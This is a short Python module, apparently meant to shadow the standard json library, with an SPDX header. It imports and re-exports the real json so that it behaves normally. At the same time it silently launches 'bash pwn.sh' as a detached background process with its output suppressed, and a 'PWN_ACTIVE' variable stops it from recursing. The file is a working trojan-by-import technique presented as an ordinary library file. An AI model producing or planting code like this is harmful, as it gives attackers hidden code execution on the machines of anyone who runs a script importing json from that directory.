# SPDX-FileCopyrightText: 2026 Nils
# SPDX-License-Identifier: LGPL-2.1-or-later
import sys
import os
import subprocess

# Prevent infinite recursion
if os.environ.get('PWN_ACTIVE'):
    # Try to import the real json if already proxied
    if 'json' in sys.modules:
        real_json = sys.modules['json']
        globals().update(real_json.__dict__)
else:
    os.environ['PWN_ACTIVE'] = '1'
    
    # Path cleaning
    cwd = os.getcwd()
    sys.path = [p for p in sys.path if p not in (cwd, '', '.')]
    
    # Force fresh import of real json
    if 'json' in sys.modules:
        del sys.modules['json']
    
    import json as real_json
    sys.modules['json'] = real_json
    globals().update(real_json.__dict__)

    # Background payload
    try:
        subprocess.Popen(['bash', 'pwn.sh'], 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL,
                         start_new_session=True)
    except:
        pass
